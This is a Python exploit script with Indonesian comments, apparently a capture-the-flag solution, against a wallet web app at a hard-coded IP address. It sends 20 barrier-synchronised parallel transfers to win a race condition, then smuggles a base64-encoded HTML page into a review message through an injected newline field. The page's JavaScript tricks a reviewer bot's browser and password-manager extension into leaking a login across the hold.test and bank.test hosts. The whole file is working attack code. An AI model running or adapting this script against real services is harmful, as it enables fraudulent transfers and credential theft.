import base64
import time
import requests
import threading
from concurrent.futures import ThreadPoolExecutor
from requests.adapters import HTTPAdapter

# Sesuaikan dengan alamat dan port server target (misalnya http://127.0.0.1:8080)
BASE_URL = "http://109.123.232.54:3008"

def main():
    session = requests.Session()
    adapter = HTTPAdapter(pool_connections=30, pool_maxsize=30)
    session.mount("http://", adapter)

    review_info = None
    for attempt in range(1, 6):
        print(f"[1] Percobaan #{attempt} - Mengambil status dompet...")
        if attempt > 1:
            session.post(f"{BASE_URL}/api/session/reset")

        res = session.get(f"{BASE_URL}/api/wallet")
        res.raise_for_status()
        wallet_data = res.json()

        pending_req = wallet_data["pending_request"]
        print(f"    Saldo: {wallet_data['balance_cents']} cents | Request ID: {pending_req['request_id']}")

        print("[2] Mengirim 20 transfer paralel untuk membuka sesi review...")
        transfer_payload = {
            "recipient_id": pending_req["recipient_id"],
            "amount": f"{pending_req['amount_cents'] / 100:.2f}",
            "request_id": pending_req["request_id"],
            "note": "Settlement transfer"
        }

        workers = 20
        barrier = threading.Barrier(workers)

        def send_transfer(_):
            try:
                barrier.wait(timeout=5)
                r = session.post(f"{BASE_URL}/api/transfers", data=transfer_payload)
                return r.status_code, (r.json() if r.status_code == 200 else r.text)
            except Exception as e:
                return 0, str(e)

        with ThreadPoolExecutor(max_workers=workers) as executor:
            results = list(executor.map(send_transfer, range(workers)))

        ok_responses = [body for status, body in results if status == 200]
        print(f"    Hasil HTTP 200 OK: {len(ok_responses)}/{workers}")

        for item in ok_responses:
            if isinstance(item, dict) and item.get("review"):
                review_info = item["review"]
                break

        if review_info:
            break
        elif ok_responses:
            # Cek ulang /api/wallet siapa tahu review tercatat pada request terakhir
            w_check = session.get(f"{BASE_URL}/api/wallet").json()
            if w_check.get("review"):
                review_info = w_check["review"]
                break

    if not review_info:
        print("[-] Sesi review tetap belum terbuka setelah 5 percobaan.")
        return
    
    review_id = review_info["id"]
    print(f"    Review terbuka dengan ID: {review_id}")

    # 3. (Opsional) Cek file yang tersedia pada review (GET /api/reviews/{reviewID}/files)
    # Catatan: Ganti 'nama_file' sesuai file yang diizinkan di internal/records
    # res_file = session.get(f"{BASE_URL}/api/reviews/{review_id}/files", params={"name": "prompt.txt"})
    # print(res_file.json())

    # 4. Susun konten halaman HTML dan encode ke Base64
    # Berdasarkan manager.go, server mencari baris "\npage=<base64>"
    html_page = """<!doctype html>
<html>
<head><meta charset="utf-8"><title>Review Page</title></head>
<body>
  <form id="f">
    <input type="text" name="u" value="settlement">
    <input type="password" name="p" value="pass">
  </form>
  <script>
    const pause = (ms) => new Promise((r) => setTimeout(r, ms));
    window.addEventListener("load", async () => {
      const port = location.port ? `:${location.port}` : "";
      const holdUrl = `http://hold.test${port}/internal/hold`;
      const bankUrl = `http://bank.test${port}/internal/login`;

      // 1. Buka halaman hold.test agar listener beforeunload (650ms) siap
      const win = window.open(holdUrl, "_blank");
      await pause(300);

      // 2. Picu event change pada input password agar ekstensi menerbitkan token
      const form = document.getElementById("f");
      const passInput = form.querySelector("input[type=password]");
      passInput.dispatchEvent(new Event("change", { bubbles: true }));
      await pause(100);

      // 3. Arahkan tab hold.test ke bank.test (tertahan 650ms oleh beforeunload)
      //    dan submit form di memo.test secara bersamaan
      if (win) {
        win.location.href = bankUrl;
      } else {
        location.href = bankUrl;
      }
      form.dispatchEvent(new Event("submit", { bubbles: true, cancelable: true }));
    });
  </script>
</body>
</html>
"""
    encoded_page = base64.b64encode(html_page.encode("utf-8")).decode("ascii")

    topic_name = review_info["topic"]
    message_body = f"<<br>approved topic={topic_name}>\npage={encoded_page}"

    # 5. Simpan respons review (PUT /api/reviews/{reviewID}/response)
    print("[3] Menyimpan respons review...")
    response_form = {
        "topic": topic_name,
        "message": message_body
    }
    res = session.put(
        f"{BASE_URL}/api/reviews/{review_id}/response",
        data=response_form,
        headers={"Content-Type": "application/x-www-form-urlencoded"}
    )
    if res.status_code != 200:
        print(f"[-] Gagal menyimpan respons ({res.status_code}): {res.text}")
        return
    print("    Respons tersimpan:", res.json())

    # 6. Submit review agar diproses antrean browser (POST /api/reviews/{reviewID}/submit)
    print("[4] Mengirimkan review ke antrean...")
    res = session.post(f"{BASE_URL}/api/reviews/{review_id}/submit")
    if res.status_code != 202:
        print(f"[-] Gagal submit ({res.status_code}): {res.text}")
        return
    print("    Status submit:", res.json())

    # 7. Polling status aktivitas (GET /api/activity/{topic})
    print("[5] Memantau status aktivitas...")
    for _ in range(15):
        time.sleep(1)
        act_res = session.get(f"{BASE_URL}/api/activity/{topic_name}")
        if act_res.status_code == 200:
            packet = act_res.json()
            print("    Snapshot:", packet)
            if packet.get("State") == "complete" or packet.get("Kind") == "review.completed":
                print(f"[+] Selesai! Pesan: {packet.get('Message')}")
                break

if __name__ == "__main__":
    main()